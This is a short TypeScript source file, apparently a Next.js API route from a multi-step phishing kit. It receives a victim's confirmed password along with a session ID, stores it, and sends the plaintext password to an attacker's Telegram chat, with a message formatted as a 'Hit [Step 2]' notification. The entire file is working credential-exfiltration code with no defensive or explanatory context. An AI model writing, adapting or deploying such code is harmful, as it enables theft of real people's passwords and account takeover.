import { NextResponse } from 'next/server';
import { sessions } from '../step1/route';

export async function POST(request: Request) {
  try {
    const { sessionId, confirmPassword } = await request.json();
    if (!sessions[sessionId]) return NextResponse.json({ success: false, message: 'Invalid session' });

    sessions[sessionId].confirmPassword = confirmPassword;

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `🔄 *Hit [Step 2]*\n🆔 ID: \`${sessionId}\`\n🔐 Confirm Pass: \`${confirmPassword}\``,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    return NextResponse.json({ success: false }, { status: 500 });
  }
}
